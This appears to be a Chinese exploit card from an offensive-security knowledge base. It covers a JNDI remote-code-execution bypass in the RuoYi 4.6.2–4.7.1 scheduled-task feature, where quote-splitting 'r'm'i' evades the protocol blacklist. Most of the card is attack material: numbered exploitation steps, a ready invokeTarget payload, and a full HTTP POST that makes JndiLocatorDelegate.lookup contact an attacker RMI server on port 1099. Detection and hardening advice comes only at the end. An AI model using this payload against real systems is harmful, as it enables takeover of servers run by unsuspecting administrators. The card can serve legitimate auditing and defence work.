---
id: web-java-rce-ruoyi-job-single-quote-protocol-blacklist-bypass-jndi
title: RuoYi 4.6.2–4.7.1 定时任务协议黑名单单引号拆分绕过：r'm'i 经参数引号剥离还原为 rmi，JndiLocatorDelegate.lookup 触发 JNDI RCE
type: scenario
domain: web
path: web/java/rce
technique: ruoyi-job-protocol-blacklist-single-quote-strip-jndi
aliases:
- RuoYi 单引号绕过
- 若依 rmi 黑名单绕过
- JobInvokeUtil 引号过滤绕过
- JndiLocatorDelegate.lookup
- 定时任务 r'm'i
tags:
- java
- ruoyi
- quartz
- invoke-target
- blacklist-bypass
- jndi
- rmi
- jndi-exploit
- rce
- code-audit
cve: []
severity: critical
confidence: high
status: verified
affected_versions: '>= 4.6.2 且 < 4.7.2（原文版本分节标记；4.7.2 起 JOB_ERROR_STR 加入 org.springframework.jndi 等类名黑名单）'
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V842
  verified_at: '2026-11-16T03:17:30+08:00'
  notes: 已对照原文与20张图核对；单引号拆分协议绕过为原文PoC，未实测；参数切分按原文截图(普通逗号split)修正表述
---

## 一句话结论

RuoYi 4.6.2 到 4.7.1 的定时任务在保存/编辑时只对 invokeTarget 原文做 rmi、ldap、http(s) 协议子串黑名单检查，而 `JobInvokeUtil.getMethodParams()` 解析字符串参数时会把参数内所有单引号删掉；因此提交 `org.springframework.jndi.JndiLocatorDelegate.lookup('r'm'i://attacker:1099/refObj')` 可以绕过检查，反射调用时实际参数已还原为 `rmi://attacker:1099/refObj`，由应用进程发起 RMI JNDI 查询，配合恶意 RMI/LDAP 服务完成 RCE。

## 原理

- 黑名单与参数解析是两套互不衔接的逻辑：`JobController.addSave/editSave` 用 `StringUtils.containsIgnoreCase(invokeTarget, "rmi://" / "ldap://" / "http(s)")` 检查整串原文；随后 `JobInvokeUtil.getMethodParams` 用 `StringUtils.substringBetween(invokeTarget, "(", ")")` 取出参数串、按逗号切分（原文截图的 split 正则即 `,`，逗号会造成截断），若参数段含单引号则 `StringUtils.replace(str, "'", "")` 删除全部单引号后作为 String 参数传入。
- 因为 `r'm'i://` 原文中不存在连续子串 `rmi://`，`containsIgnoreCase` 检查通过；引号剥离发生在参数解析阶段，最终传给 lookup 的字符串恰好是 `rmi://...`，黑名单检查的字符串与实际执行的字符串不一致。
- sink 选择：`org.springframework.jndi.JndiLocatorDelegate` 是 public 类、有 public 无参构造，`lookup(String)` 为类自身声明的 public 方法，满足 `JobInvokeUtil` 对「无参构造 + 类自身声明 public 方法」的要求；其内部经 JndiTemplate 调用 `InitialContext.lookup`，由目标应用发起 JNDI 连接。
- 攻击者控制 RMI/LDAP 服务返回恶意 Reference 或本地工厂对象：低版本 JDK 可直接从远程 codebase 加载类；高版本 JDK 可用 JNDIExploit 等本地工厂链（如 Tomcat BeanFactory + ELProcessor），lookup 阶段完成对象实例化时执行命令。
- 参数解析还有一个附带限制：参数只取第一个 `(` 到第一个 `)` 之间的内容，payload 参数内不能再出现右括号，否则其后内容被丢弃；因此同版本下 `javax.el.ELProcessor#eval` 这类表达式载荷（表达式自带右括号）无法直接使用。

## 触发条件

- RuoYi 4.6.2 至 4.7.1（只有协议串黑名单，尚未加入 JOB_ERROR_STR 类名黑名单）。
- 攻击者拥有定时任务新增/运行权限（默认 admin，或被授予 `monitor:job:add` / `monitor:job:run` 的角色）。
- 目标可出网访问攻击者的 RMI/LDAP 服务；JDK 未禁用远程 codebase，或攻击者使用本地工厂型 JNDI 利用服务。

## 利用步骤

1. 启动 JNDI 利用服务（如 JNDIExploit，RMI 监听 1099，或自建恶意 RMI Registry 返回 Reference）。
2. 登录后台，在「系统监控 → 定时任务」新增任务，`invokeTarget` 填 `org.springframework.jndi.JndiLocatorDelegate.lookup('r'm'i://attacker:1099/refObj')`，cron 表达式任选。
3. 立即执行该任务（`/monitor/job/run`）或等待 cron 触发。
4. 目标应用发起 RMI 查询，JNDI 服务返回恶意 Reference/对象，完成类加载或本地工厂利用，执行命令。
5. 清理任务与 JNDI 服务。

## PoC

```text
invokeTarget:
org.springframework.jndi.JndiLocatorDelegate.lookup('r'm'i://127.0.0.1:1099/refObj')
```

```http
POST /monitor/job/add HTTP/1.1
Host: target
Cookie: JSESSIONID=<admin 会话>
Content-Type: application/x-www-form-urlencoded

jobName=test&jobGroup=DEFAULT&invokeTarget=org.springframework.jndi.JndiLocatorDelegate.lookup('r'm'i://attacker:1099/refObj')&cronExpression=0/10 * * * * ?&misfirePolicy=1&concurrent=0&status=0
```

## 变体与关联

- 同版本黑名单只枚举三种协议前缀：`ldaps://`（在自建 LDAP 服务上启用 TLS）、`ftp://`、`file://` 都可原样使用，无需引号拆分；`file://` 可衔接不出网本地载荷（见关联卡）。
- 大小写混合无意义：`containsIgnoreCase` 大小写不敏感。
- 引号剥离只作用于参数段，类名段不能插引号，因此 4.7.2 的类名黑名单（`org.springframework.jndi`）不能靠此法绕过，需要更换 lookup 类。
- 关联：[[web-java-rce-ruoyi-job-invoke-target-reflection-snakeyaml]]（同一反射入口与 SnakeYAML 出网链）、[[web-java-rce-ruoyi-job-invoke-initialcontext-jndi-ldap-rce]]（InitialContext 同 sink 的另一种写法）、[[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]（JNDI 远程 codebase 原理）。

## 检测与防御

- 检测：invokeTarget 中出现夹在协议名里的单引号（`r'm'i`、`l'd'a'p`）、`JndiLocatorDelegate` 等 lookup 类；任务创建后立即运行；应用进程向陌生主机发起 1099/1389 连接。
- 修复：升级 4.7.2+（增加类名黑名单）并最终升级到启用白名单的版本；不要用字符串黑名单，改为结构化白名单校验类名、方法名与参数。
- 加固：定时任务权限收敛到必要管理员；出站限制 RMI/LDAP 端口；高版本 JDK 关闭 JNDI 远程 codebase（`com.sun.jndi.ldap.object.trustURLCodebase=false`）。
